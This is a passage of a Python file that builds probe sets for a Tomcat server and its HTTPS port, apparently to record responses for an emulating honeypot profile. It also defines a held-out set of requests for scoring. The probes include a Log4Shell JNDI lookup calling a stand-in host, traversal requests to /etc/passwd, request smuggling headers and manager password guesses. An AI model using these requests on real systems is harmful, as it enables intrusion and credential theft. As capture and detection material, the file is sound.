    Connection header shares its route with the kept-alive one."""
    _, target, version, connection = form[:4]
    return "keep-alive" in connection or version == "HTTP/1.0" or target.startswith(SESSION_PATHS)


def held_out_over_tls() -> set:
    return {essence(p, "tls") for p in holdout_tls()}


def mirrored(plain: list, tls: list) -> list:
    """Copies of the plain probes that must be asked of both ports and that the TLS list lacks,
    except those that would send a held-out request."""
    have = {form_of(p) for p in tls}
    held = held_out_over_tls()
    out = []
    for p in plain:
        form = form_of(p)
        if form is None or form in have or not told_apart(form) or essence(p, "tls") in held:
            continue
        have.add(form)
        out.append(dict(p, tags=list(p["tags"])))
    return out


def surface_gaps(files: dict) -> list:
    """What the compiled set asks of one port only although it must ask both."""
    probes = {"http": [], "https": []}
    for spec in files.values():
        for p in spec[2]:
            transport = p.get("transport", spec[1].get("transport", "tcp"))
            service = p.get("service", spec[1].get("service"))
            if service == "http" or transport == "tls":
                probes[service].append(p)
    held = held_out_over_tls()
    out = []
    forms = {s: {form_of(p): p for p in ps if form_of(p)} for s, ps in probes.items()}
    if any(not p["steps"] for p in probes["http"]):
        # nmap.yaml is only listed here (no Docker): NMAP_REQUESTS are its payloads asked over TLS.
        for name, data in NMAP_REQUESTS:
            probe_ = raw(f"nmap-{name}", "", [], data)
            forms["http"].setdefault(form_of(probe_), probe_)
    for service, other in (("http", "https"), ("https", "http")):
        for form, p in forms[service].items():
            if form in forms[other] or not told_apart(form):
                continue
            if service == "http" and essence(p, "tls") in held:
                continue
            out.append(f"tomcat/{p['id']} is asked of {service} only")
    # A wait for the server's close is asked of both, over TLS long enough to tell 20 s from 60 s.
    for p in probes["http"]:
        if not p["steps"]:
            continue  # a probe known only by its listing (nmap.yaml without Docker)
        kind, wait = p["steps"][-1]
        if (kind != "recv" or wait.get("until") != "close" or wait.get("timeout_ms", 0) < 30000
                or "body-not-sent" in p["tags"]):
            continue
        sends = [v for k, v in p["steps"] if k == "send"]
        twins = [q for q in probes["https"] if [v for k, v in q["steps"] if k == "send"] == sends
                 and q["steps"][-1][1].get("until") == "close" and 30000 <= q["steps"][-1][1]["timeout_ms"] < 60000]
        if not twins:
            out.append(f"tomcat/{p['id']} has no TLS twin that tells the connectors' timeouts apart")
    return out


def order_gaps(files: dict) -> list:
    """What the naming of the TLS probes and of the classes must keep (see TLS_PREFIX)."""
    probes = [(p, p.get("transport", spec[1].get("transport", "tcp")), p.get("service", spec[1].get("service")))
              for spec in files.values() for p in spec[2]]
    plain, over = {}, {}
    for p, transport, service in probes:
        sends = tuple(v for k, v in p["steps"] if k == "send")
        if sends and (service == "http" or transport == "tls"):
            (over if transport == "tls" else plain).setdefault(sends, []).append(p["id"])
    out = [f"tomcat/{min(ids)} sends what tomcat/{min(plain[sends])} sends and sorts after it"
           for sends, ids in over.items() if sends in plain and not min(ids) < min(plain[sends])]
    classes = {t[len("class:"):] for p, _, _ in probes for t in p["tags"] if t.startswith("class:")}
    for name in sorted(classes):
        if not name.startswith("tls-") and f"tls-{name}" in classes and not name < f"tls-{name}":
            out.append(f"class {name} is tried after its TLS twin")
    return out


#: The connectors' `Keep-Alive: timeout=` (seconds) by whether the request came over TLS.
CONNECTOR_TIMEOUT = {False: "20", True: "60"}


def bundle_gaps(bundle: str) -> list:
    """What a compiled profile of these sets gets wrong that can be read from its routes: a
    generalised rule that writes one connector's timeout and is open to the other port, a
    drawn-name route of a missing page that takes a real resource, a PUT name length without a
    route."""
    import yaml

    routes = []
    loader = getattr(yaml, "CSafeLoader", yaml.SafeLoader)
    for path in sorted(glob.glob(os.path.join(bundle, "routes", "*.yaml"))):
        with open(path, encoding="utf-8") as f:
            doc = yaml.load(f, Loader=loader)
        routes += doc["routes"] if isinstance(doc, dict) else doc
    out = []
    drawn_404, put_lengths = [], set()
    for r in routes:
        rid, match, response = r["id"], r.get("match", {}), r.get("response", {})
        when = (r.get("when") or {}).get("all", [r.get("when") or {}])
        headers = json.dumps(response.get("headers", []))
        if "class" in match:
            tls = next((c["tls"] for c in when if "tls" in c), None)
            for timeout in set(re.findall(r"Keep-Alive: timeout=([0-9]+)", headers)):
                if tls is None or CONNECTOR_TIMEOUT[tls] != timeout:
                    other = {None: "both ports", True: "the TLS port", False: "the plain port"}[tls]
                    out.append(f"{rid} writes timeout={timeout} and answers on {other}")
        parametric = match.get("parametric")
        if not parametric:
            continue
        params = {c["field"]["name"]: c["field"]["value"].get("regex", "") for c in when
                  if c.get("field", {}).get("from") == "param"}
        length = re.fullmatch(r"\^\[A-Za-z0-9\]\{([0-9]+)\}\$", next(iter(params.values()), ""))
        if len(params) != 1 or not length:
            continue
        name, n = next(iter(params)), int(length.group(1))
        pattern = parametric["path"]
        if parametric.get("method", {}).get("equals") == "PUT" and pattern == "/{" + name + "}.jsp/":
            put_lengths.add(n)
        if " 404" in response.get("status", "") and parametric.get("method", {}).get("equals") == "GET":
            before, _, after = pattern.partition("{" + name + "}")
            drawn_404.append((rid, re.compile(re.escape(before) + f"[A-Za-z0-9]{{{n}}}" + re.escape(after))))
    for rid, pattern in drawn_404:
        out += [f"{rid} answers {path} with the missing page" for path in RESOURCES if pattern.fullmatch(path)]
    out += [f"no route for PUT of a JSP name of {n} characters" for n in (5, *PUT_NAME_LENGTHS)
            if n not in put_lengths]
    return sorted(set(out))


def conditional() -> list:
    """Requests built from the validators the server sent (format 2), and fixed dates."""
    ETAG = r'(?mi)^ETag:[ \t]*((?:W/)?"[^"\r\n]*")'
    LAST_MODIFIED = r"(?mi)^Last-Modified:[ \t]*([^\r\n]+)"
    P = []

    def two(pid, desc, path, first_extract, headers, method="GET"):
        P.append(probe(pid, desc, ["conditional", "keepalive"],
                       send(req(target=path, conn="keep-alive")),
                       recv({"until": "idle", "idle_ms": 900, "timeout_ms": 8000, "extract": first_extract}),
                       send(req(method=method, target=path, headers=headers, conn="close")), recv(RC)))

    for path in ["/favicon.ico", "/tomcat.css", "/portal/css/site.css", "/portal/about.html"]:
        n = slug(path)
        two(f"inm-{n}", f"{path}: If-None-Match the returned ETag", path, {"etag": ETAG}, ["If-None-Match: {{var.etag}}"])
        two(f"ims-{n}", f"{path}: If-Modified-Since its Last-Modified", path, {"lm": LAST_MODIFIED},
            ["If-Modified-Since: {{var.lm}}"])
        two(f"inm-head-{n}", f"{path}: HEAD with If-None-Match", path, {"etag": ETAG}, ["If-None-Match: {{var.etag}}"],
            "HEAD")
    for path in ["/favicon.ico", "/portal/css/site.css"]:
        n = slug(path)
        two(f"inm-other-{n}", f"{path}: If-None-Match another tag", path, {"etag": ETAG},
            ['If-None-Match: W/"1-1"'])
        two(f"im-other-{n}", f"{path}: If-Match another tag", path, {"etag": ETAG}, ['If-Match: "other"'])
        two(f"inm-list-{n}", f"{path}: If-None-Match a list holding the returned ETag", path, {"etag": ETAG},
            ['If-None-Match: "a", {{var.etag}}'])
        two(f"inm-star-{n}", f"{path}: If-None-Match *", path, {"etag": ETAG}, ["If-None-Match: *"])
        P.append(one(f"ims-past-{n}", f"{path}: If-Modified-Since long ago", ["conditional"],
                     **R("GET", path, "close", headers=["If-Modified-Since: Sat, 01 Jan 2000 00:00:00 GMT"])))
        P.append(one(f"ims-bad-{n}", f"{path}: If-Modified-Since that is no date", ["conditional"],
                     **R("GET", path, "close", headers=["If-Modified-Since: yesterday"])))
    for name, header in [
        ("first", "Range: bytes=0-99"), ("suffix", "Range: bytes=-100"), ("open", "Range: bytes=100-"),
        ("multi", "Range: bytes=0-9,20-29"), ("beyond", "Range: bytes=9000000-"), ("bad", "Range: bytes=abc"),
        ("unit", "Range: items=0-9"),
    ]:
        P.append(one(f"range-{name}-favicon", f"favicon.ico with {header}", ["conditional"],
                     **R("GET", "/favicon.ico", "close", headers=[header])))
        P.append(one(f"range-{name}-portal", f"The portal stylesheet with {header}", ["conditional"],
                     **R("GET", "/portal/css/site.css", "close", headers=[header])))
    P.append(one("range-root", "The welcome page (a JSP) with a range", ["conditional"],
                 **R("GET", "/", "close", headers=["Range: bytes=0-99"])))
    return P


def raw(pid, desc, tags, payload, wait=RC):
    return probe(pid, desc, tags, send(payload), recv(wait))


#: The bytes Tomcat refuses anywhere in a request-target and that a scanner sends raw. The
#: compiler has no rule for them in a query (profile README.md): these probes are the captured
#: evidence for one.
REFUSED_QUERY = [("quote", '"'), ("lt", "<"), ("gt", ">"), ("bracket-open", "["), ("bracket-close", "]"),
                 ("brace-open", "{"), ("brace-close", "}"), ("pipe", "|"), ("caret", "^"), ("backtick", "`"),
                 ("backslash", "\\"), ("hash", "#")]

#: A Log4Shell request as scanners send it, raw, on the pages they try. The page of the refusal
#: writes the target, so the name in it is fixed: a drawn part of a value cannot be compiled.
JNDI = "?x=${jndi:ldap://callback.invalid/a}"


def refused_queries() -> list:
    """Raw bytes in a query that the server refuses with 400."""
    h = "Host: {{target.host}}\r\n"
    P = [raw(f"query-refused-{name}", f"A raw {ch} in the query", ["malformed", "query"],
             f"GET /?a={ch}b HTTP/1.1\r\n{h}Connection: close\r\n\r\n") for name, ch in REFUSED_QUERY]
    P += [raw(f"query-jndi-{slug(path)}", f"A raw JNDI lookup in a query of {path}", ["malformed", "query"],
              f"GET {path}{JNDI} HTTP/1.1\r\n{h}Connection: close\r\n\r\n")
          for path in ["/", "/portal/", "/manager/html"]]
    return P


def malformed() -> list:
    h = "Host: {{target.host}}\r\n"
    bad = ["malformed"]
    P = [
        raw("request-line-no-version", "No HTTP version", bad, "GET /\r\n\r\n"),
        raw("request-line-http09-headers", "No version, with headers", bad, f"GET /\r\n{h}\r\n"),
        raw("request-line-bad-version", "HTTP/9.9", bad, f"GET / HTTP/9.9\r\n{h}Connection: close\r\n\r\n"),
        raw("request-line-version-12", "HTTP/1.2", bad, f"GET / HTTP/1.2\r\n{h}Connection: close\r\n\r\n"),
        raw("request-line-http2", "The HTTP/2 preface", bad, "PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"),
        raw("request-line-garbage", "Not a request", bad, "hello\r\n\r\n"),
        raw("request-line-empty", "Empty lines then nothing", bad, "\r\n\r\n"),
        raw("request-line-spaces", "Two spaces after the method", bad, f"GET  / HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("request-line-lf", "Bare LF line endings", bad, "GET / HTTP/1.1\nHost: {{target.host}}\nConnection: close\n\n"),
        raw("request-line-tab", "Tab separators", bad, f"GET\t/\tHTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("request-absolute", "An absolute-form target", bad,
            f"GET http://{{{{target.host}}}}/ HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("request-no-slash", "A target without a slash", bad, f"GET index.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("request-leading-lines", "Empty lines before the request", bad,
            f"\r\n\r\nGET / HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("no-host-11", "HTTP/1.1 without Host", bad, "GET / HTTP/1.1\r\nConnection: close\r\n\r\n"),
        raw("two-hosts", "Two Host headers", bad, f"GET / HTTP/1.1\r\n{h}Host: other.example\r\nConnection: close\r\n\r\n"),
        raw("host-bad", "A Host with spaces", bad, "GET / HTTP/1.1\r\nHost: a b\r\nConnection: close\r\n\r\n"),
        raw("header-no-colon", "A header line without colon", bad, f"GET / HTTP/1.1\r\n{h}broken\r\nConnection: close\r\n\r\n"),
        raw("header-space-colon", "A space before the colon", bad,
            f"GET / HTTP/1.1\r\n{h}X-A : 1\r\nConnection: close\r\n\r\n"),
        raw("header-obs-fold", "A folded header", bad, f"GET / HTTP/1.1\r\n{h}X-A: 1\r\n  2\r\nConnection: close\r\n\r\n"),
        raw("header-nul", "A NUL in a header", bad, f"GET / HTTP/1.1\r\n{h}X-A: a\x00b\r\nConnection: close\r\n\r\n"),
        raw("cl-te", "Content-Length with Transfer-Encoding", bad,
            f"POST / HTTP/1.1\r\n{h}Content-Length: 4\r\nTransfer-Encoding: chunked\r\nConnection: close\r\n\r\n0\r\n\r\n"),
        raw("cl-two", "Two different lengths", bad,
            f"POST / HTTP/1.1\r\n{h}Content-Length: 1\r\nContent-Length: 2\r\nConnection: close\r\n\r\nab"),
        raw("cl-bad", "A length that is no number", bad,
            f"POST / HTTP/1.1\r\n{h}Content-Length: nope\r\nConnection: close\r\n\r\n"),
        raw("cl-negative", "A negative length", bad, f"POST / HTTP/1.1\r\n{h}Content-Length: -1\r\nConnection: close\r\n\r\n"),
        raw("te-unknown", "An unknown transfer encoding", bad,
            f"POST / HTTP/1.1\r\n{h}Transfer-Encoding: nope\r\nConnection: close\r\n\r\n"),
        raw("chunk-bad", "A chunk size that is no number", bad,
            f"POST /portal/j_security_check HTTP/1.1\r\n{h}Transfer-Encoding: chunked\r\nConnection: close\r\n\r\nzz\r\nx\r\n0\r\n\r\n"),
        raw("uri-long", "A request-target of 9000 bytes", bad, f"GET /{'a' * 9000} HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-4000", "A request-target of 4000 bytes", bad, f"GET /{'b' * 4000} HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("header-long", "A header value of 9000 bytes", bad,
            f"GET / HTTP/1.1\r\n{h}X-Long: {'c' * 9000}\r\nConnection: close\r\n\r\n"),
        raw("header-4000", "A header value of 4000 bytes", bad,
            f"GET / HTTP/1.1\r\n{h}X-Long: {'d' * 4000}\r\nConnection: close\r\n\r\n"),
        raw("header-many", "120 headers", bad,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(120)) + "Connection: close\r\n\r\n"),
        raw("uri-nul", "An encoded NUL in the path", bad, f"GET /a%00b HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-encoded-slash", "An encoded slash", bad, f"GET /portal%2findex.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-encoded-backslash", "An encoded backslash", bad, f"GET /%5c HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-backslash", "A backslash", bad, f"GET /a\\b HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-dotdot-out", "A parent segment above the root", bad, f"GET /../etc/passwd HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-dotdot-encoded", "Encoded parent segments", bad, f"GET /%2e%2e/%2e%2e/etc/passwd HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-percent-bad", "An invalid escape", bad, f"GET /%zz HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-percent-short", "A cut escape", bad, f"GET /a%2 HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-space", "A space in the target", bad, f"GET /a b HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-fragment", "A fragment in the target", bad, f"GET /index.jsp#x HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-quote", "A quote and angle brackets in the path", bad, f'GET /a"<b> HTTP/1.1\r\n{h}Connection: close\r\n\r\n'),
        raw("uri-utf8", "Raw UTF-8 in the path", bad, f"GET /caf\xc3\xa9 HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-semicolon-jsessionid", "A path parameter", bad,
            f"GET /index.jsp;jsessionid=0123456789ABCDEF HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-semicolon-bare", "A bare path parameter", bad, f"GET /portal;x/index.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-double-slash", "Double slashes", bad, f"GET //portal//index.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-dot-segments", "Dot segments", bad, f"GET /portal/./css/../index.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-encoded-letter", "A percent-encoded letter", bad, f"GET /inde%78.jsp HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-upper", "A file in capitals", bad, f"GET /FAVICON.ICO HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-trailing-dot", "A trailing dot", bad, f"GET /index.jsp. HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-jsp-data", "A JSP source disclosure form", bad, f"GET /index.jsp::$DATA HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("uri-jsp-space", "A JSP with an encoded space", bad, f"GET /index.jsp%20 HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("pipelined", "Two pipelined requests", ["pipeline"],
            f"GET /portal/api/status HTTP/1.1\r\n{h}\r\nGET /portal/api/products HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("tls-on-http", "A TLS client hello on the plain port", bad,
            "\x16\x03\x01\x00\x2e\x01\x00\x00\x2a\x03\x03" + "\x00" * 32 + "\x00\x00\x02\x00\x2f\x01\x00"),
        raw("ssh-on-http", "An SSH identification on the plain port", bad, "SSH-2.0-OpenSSH_9.9\r\n"),
        raw("null-bytes", "Only NUL bytes", bad, "\x00" * 16),
        raw("cr-only", "A CR in the request line", bad, f"GET /\rindex HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
    ]
    return P + refused_queries()


def tls_port() -> list:
    """Plain bytes sent to the HTTPS port (the server answers them itself)."""
    h = "Host: {{target.host}}\r\n"
    plain = {"transport": "tcp", "service": "https"}
    P = [
        raw("plain-get-on-tls", "A plain GET on the HTTPS port", ["tls-port"],
            f"GET / HTTP/1.1\r\n{h}Connection: close\r\n\r\n"),
        raw("plain-post-on-tls", "A plain POST on the HTTPS port", ["tls-port"],
            f"POST /manager/html HTTP/1.1\r\n{h}Content-Length: 0\r\nConnection: close\r\n\r\n"),
        raw("plain-10-on-tls", "A plain HTTP/1.0 request on the HTTPS port", ["tls-port"], "GET / HTTP/1.0\r\n\r\n"),
    ]
    for p in P:
        p.update(plain)
    return P


def limits() -> list:
    """The limits, timeouts and odd input a scanner or a honeypot detector tries: every probe is
    tagged `extra`, so that the group can be captured by itself."""
    h = "Host: {{target.host}}\r\n"
    tag = ["extra"]
    close = "Connection: close\r\n"
    P = [
        raw("pipelined-105", "105 pipelined requests on one connection", tag + ["pipeline"],
            f"GET /portal/api/status HTTP/1.1\r\n{h}\r\n" * 105),
        raw("uri-7900", "A request-target of 7900 bytes", tag, f"GET /{'a' * 7900} HTTP/1.1\r\n{h}{close}\r\n"),
        raw("uri-8300", "A request-target of 8300 bytes", tag, f"GET /{'a' * 8300} HTTP/1.1\r\n{h}{close}\r\n"),
        raw("header-7900", "A header value of 7900 bytes", tag,
            f"GET / HTTP/1.1\r\n{h}X-Long: {'c' * 7900}\r\n{close}\r\n"),
        raw("header-8300", "A header value of 8300 bytes", tag,
            f"GET / HTTP/1.1\r\n{h}X-Long: {'c' * 8300}\r\n{close}\r\n"),
        raw("headers-60", "62 header lines", tag,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(60)) + close + "\r\n"),
        raw("headers-96", "98 header lines", tag,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(96)) + close + "\r\n"),
        raw("headers-105", "107 header lines", tag,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(105)) + close + "\r\n"),
        raw("header-lines-100", "100 header lines", tag,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(98)) + close + "\r\n"),
        raw("header-lines-101", "101 header lines", tag,
            "GET / HTTP/1.1\r\n" + h + "".join(f"X-H{i}: v\r\n" for i in range(99)) + close + "\r\n"),
        raw("huge-body-get", "GET / declaring a body of 4 GB that is never sent", tag + ["body-not-sent"],
            f"GET / HTTP/1.1\r\n{h}Content-Length: 4000000000\r\n\r\n", rc(30000)),
        raw("huge-body-post", "POST / declaring a body of 4 GB that is never sent", tag + ["body-not-sent"],
            f"POST / HTTP/1.1\r\n{h}Content-Length: 4000000000\r\n\r\n", rc(30000)),
        raw("partial-request-line", "Half a request line, then silence", tag, PARTIAL_LINE, rc(30000)),
        raw("partial-headers", "A request head that never ends", tag, PARTIAL_HEAD, rc(30000)),
        raw("partial-body", "A form whose body never arrives whole", tag + ["body-not-sent"],
            f"POST /portal/j_security_check HTTP/1.1\r\n{h}Content-Length: 100\r\n\r\nj_u", rc(30000)),
        raw("proxy-get-external", "The open-proxy question: GET of another site", tag,
            "GET http://www.google.com/ HTTP/1.0\r\nHost: www.google.com\r\n\r\n"),
        raw("proxy-head-external", "The open-proxy question: HEAD of another site", tag,
            "HEAD http://www.google.com/ HTTP/1.0\r\nHost: www.google.com\r\n\r\n"),
        raw("proxy-get-external-11", "GET of another site, HTTP/1.1", tag,
            f"GET http://www.example.org/ HTTP/1.1\r\nHost: www.example.org\r\n{close}\r\n"),
        raw("proxy-connect-10", "CONNECT to another site, HTTP/1.0", tag,
            "CONNECT www.google.com:80 HTTP/1.0\r\n\r\n"),
        raw("greet-ehlo", "An SMTP greeting", tag + ["class:mail-greeting"], "EHLO mail.example.org\r\n"),
        raw("greet-helo", "Another SMTP greeting", tag + ["class:mail-greeting"], "HELO scanner.invalid\r\n"),
        raw("greet-user", "An FTP log-in", tag + ["class:mail-greeting"], "USER anonymous\r\n"),
        raw("greet-pass", "An FTP password", tag + ["class:mail-greeting"], "PASS guest@example.org\r\n"),
        raw("greet-rtsp", "An RTSP question", tag + ["class:rtsp"],
            "OPTIONS rtsp://media.example.org/ RTSP/1.0\r\nCSeq: 1\r\n\r\n"),
        raw("greet-rtsp-describe", "Another RTSP question", tag + ["class:rtsp"],
            "DESCRIBE rtsp://media.example.org/live RTSP/1.0\r\nCSeq: 2\r\n\r\n"),
        raw("greet-sip", "A SIP question", tag + ["class:rtsp"],
            "OPTIONS sip:nm SIP/2.0\r\nCSeq: 42 OPTIONS\r\n\r\n"),
    ]
    # The request lines of nmap's http-open-proxy script (no slash after the host); its CONNECT to
    # the first site is proxy-connect-10 above.
    for name, site, methods in (("google", "www.google.com", ("GET", "HEAD")),
                                ("wikipedia", "www.wikipedia.org", ("GET", "HEAD", "CONNECT")),
                                ("history", "www.computerhistory.org", ("GET", "CONNECT"))):
        for method in methods:
            line = (f"CONNECT {site}:80 HTTP/1.0\r\n\r\n" if method == "CONNECT"
                    else f"{method} http://{site} HTTP/1.0\r\nHost: {site}\r\n\r\n")
            P.append(raw(f"proxy-nmap-{method.lower()}-{name}",
                         f"nmap http-open-proxy: {method} of {site}", tag, line))
    for p in P:
        p.setdefault("service", "http")
    for p in [raw("tls-port-ehlo", "An SMTP greeting on the HTTPS port", tag + ["tls-port"], "EHLO mail.example.org\r\n"),
              raw("tls-port-rtsp", "An RTSP question on the HTTPS port", tag + ["tls-port"],
                  "OPTIONS rtsp://media.example.org/ RTSP/1.0\r\nCSeq: 1\r\n\r\n")]:
        p.update({"transport": "tcp", "service": "https"})
        P.append(p)
    return P


#: The nmap -sV probes that find their way to a web port.
NMAP_NAMES = ("GetRequest", "HTTPOptions", "RTSPRequest", "FourOhFourRequest", "GenericLines", "Help",
              "SSLSessionReq", "TLSSessionReq", "SIPOptions", "LPDString", "SMBProgNeg", "TerminalServerCookie")


#: The prefix of a TLS probe's id. It sorts before every plain id: where both ports get the
#: very same request and answer it differently (the connector's `Keep-Alive: timeout=`), the
#: compiler puts the condition "over TLS" on the route whose id sorts first and leaves the plain
#: one as the default. Only then are the rules of both ports' families tried and told apart.
TLS_PREFIX = "a-tls-"


def flows() -> list:
    """The probes of browsers() and conditional() that send more than one request: a route they
    share with a family must exist on both ports, or the other port's default answers for it."""
    return [dict(p, tags=list(p["tags"])) for p in browsers() + conditional()
            if sum(k == "send" for k, _ in p["steps"]) > 1]


def over_tls() -> list:
    """What the HTTP files ask, over TLS: the answers to sessions, logins and redirects differ."""
    P = []
    for p in resources("tls"):
        P.append(p)
    for p in manager():
        if p["id"].startswith(("auth-00", "auth-01", "auth-02", "auth-04", "auth-05", "auth-rand16",
                               "auth-rand24", "auth-empty", "auth-bearer", "auth-head", "auth-post",
                               "auth-10-absent", "auth-two", "auth-host-manager",
                               "auth-manager-status-00", "auth-manager-text-list-00")):
            P.append(p)
    for p in portal():
        if p["id"].startswith(("login-drawn", "login-account-0", "login-admin", "login-empty-both", "login-get",
                               "protected", "session-login")):
            P.append(p)
    for path in SCANNER:
        name = slug(path)
        if path in TLS_SCANNER:
            P.append(one(f"scan-get-absent-{name}", f"GET {path}", ["scanner"], **R("GET", path, None)))
            P.append(one(f"scan-get-close-{name}", f"GET {path}, Connection close", ["scanner"],
                         **R("GET", path, "close")))
        P.append(one(f"scan-get-ka-{name}", f"GET {path}, keep-alive", ["scanner"], **R("GET", path, "keep-alive")))
    for path in ["/", "/portal/", "/manager/html", "/docs/", "/favicon.ico", "/portal/login.jsp"]:
        P.append(one(f"options-close-{slug(path)}", f"OPTIONS {path}", tags_of(path, "method"),
                     **R("OPTIONS", path, "close")))
        P.append(one(f"post-close-{slug(path)}", f"POST {path}", tags_of(path, "method"),
                     **R("POST", path, "close", headers=[FORM], body="name=test&value=1")))
        P.append(one(f"get-close-iphost-{slug(path)}", f"GET {path} with an IP address as Host",
                     tags_of(path, "host"), **R("GET", path, "close", host="198.51.100.77")))
        P.append(one(f"browser-{slug(path)}", f"GET {path} as a browser asks", tags_of(path, "client"),
                     **R("GET", path, "keep-alive", accept=BROWSER_ACCEPT,
                         headers=["Accept-Language: en-GB,en;q=0.5", "Accept-Encoding: gzip, deflate, br",
                                  "Upgrade-Insecure-Requests: 1"])))
    # The attacks' kept-alive forms, every credential (a class rule needs its members).
    P += [p for p in attacks() if "keep-alive" in form_of(p)[3]]
    # Every other form of the plain port that must be asked of both.
    P += [dict(p, tags=list(p["tags"])) for p in limits() + malformed() if p["id"] in TLS_LIMITS]
    P += mirrored(resources("plain") + hosts() + browsers() + missing() + queries() + methods() + manager()
                  + portal() + attacks() + limits() + malformed(), P)
    P += [raw(f"nmap-request-{name}", f"nmap -sV {name} request inside TLS", ["scanner"], data)
          for name, data in NMAP_REQUESTS]
    P += timers()
    have = {p["id"] for p in P}
    P += [p for p in flows() if p["id"] not in have]
    P += [p for p in refused_queries() if p["id"] in ("query-refused-bracket-open", "query-jndi-root",
                                                      "query-jndi-portal-slash")]
    # Ids are unique in a set, and a timing class holds one transport.
    for p in P:
        for k in ("transport", "service"):
            p.pop(k, None)
        p["id"] = TLS_PREFIX + p["id"]
        p["tags"] = ["class:tls-" + t[len("class:"):] if t.startswith("class:") else t for t in p["tags"]]
    return P


def compiled_files(nmap: list | None) -> dict:
    files = {
        "resources.yaml": ("Every resource of the default applications and the portal in every form",
                           PLAIN, resources("plain")),
        "hosts.yaml": ("Resources with other kinds of Host and without Host", PLAIN, hosts()),
        "clients.yaml": ("Requests as browsers and tools make them, and kept-alive connections", PLAIN, browsers()),
        "missing.yaml": ("Scanner paths and drawn missing names", PLAIN, missing()),
        "queries.yaml": ("Resources with a query they have no use for", PLAIN, queries()),
        "methods.yaml": ("Methods and request bodies", PLAIN, methods()),
        "manager.yaml": ("Brute force of the manager's Basic authentication", PLAIN, manager()),
        "portal.yaml": ("The portal's form login and its sessions", PLAIN, portal()),
        "attacks.yaml": ("The requests of known Tomcat attacks, with drawn names", PLAIN, attacks()),
        "conditional.yaml": ("Conditional and range requests", PLAIN, conditional()),
        "malformed.yaml": ("Malformed requests and other protocols", PLAIN, malformed()),
        "tls-port.yaml": ("Plain HTTP on the HTTPS port", {"transport": "tcp", "service": "https"}, tls_port()),
        "limits.yaml": ("Limits, timeouts, other sites and other protocols", PLAIN, limits()),
        "https.yaml": ("The same over TLS: resources, logins, scanner paths", TLS, over_tls()),
    }
    if nmap is not None:
        files["nmap.yaml"] = nmap
    return files


# ---------------------------------------------------------------- held out

# Requests no compiled probe sends. Written before the compile and the gate; never compiled,
# and never changed to raise a score.


def H(pid, desc, method, path, conn="close", **kw):
    return one(pid, desc, ["held-out"], **R(method, path, conn, **kw))


def holdout() -> list:
    P = [
        H("manager-auth-http10", "Wrong password over HTTP/1.0 keep-alive", "GET", "/manager/html", "keep-alive",
          version="HTTP/1.0", headers=[basic("admin", "s3cr3t")]),
        H("manager-auth-iphost", "Wrong password with an IP address as Host", "GET", "/manager/html", "close",
          host="198.51.100.23", headers=[basic("tomcat", "changeit")]),
        H("manager-auth-head", "HEAD with a wrong password", "HEAD", "/manager/html", None,
          headers=[basic("manager", "s3cret")]),
        H("manager-path-parameter", "The path-parameter way around a proxy", "GET", "/..;/manager/html", None),
        H("manager-trailing-parameter", "A path parameter after the interface", "GET", "/manager/html/..;/", "close"),
        H("manager-jsessionid", "A session id in the path of the manager", "GET",
          "/manager;jsessionid=ABCDEF0123456789/html", None),
        H("manager-encoded-letter", "A percent-encoded letter in the manager", "GET", "/manager/%68tml", "close"),
        H("manager-double-slash", "A double slash before the manager", "GET", "//manager/html", None),
        H("portal-upper", "The portal in capitals", "GET", "/PORTAL/", None),
        H("portal-double-slash", "A double slash inside the portal", "GET", "/portal//css/site.css", "keep-alive"),
        H("portal-dotdot", "A parent segment to the welcome page", "GET", "/docs/../index.jsp", None),
        H("portal-session-id", "A session id in the path of a protected page", "GET",
          "/portal/account/orders.jsp;jsessionid=0123456789ABCDEF", "close"),
        H("root-query", "A query the welcome page has no use for", "GET", "/?XDEBUG_SESSION_START=phpstorm", None),
        H("index-query", "A query on the welcome page file", "GET", "/index.jsp?x=1", "keep-alive"),
        H("api-status-gzip", "The status API accepting gzip", "GET", "/portal/api/status", None,
          headers=["Accept: application/json", "Accept-Encoding: gzip"]),
        H("about-head-10", "HEAD of a portal page over HTTP/1.0 keep-alive", "HEAD", "/portal/about.html",
          "keep-alive", version="HTTP/1.0"),
        H("css-iphost", "The portal stylesheet with an IP address as Host", "GET", "/portal/css/site.css", "close",
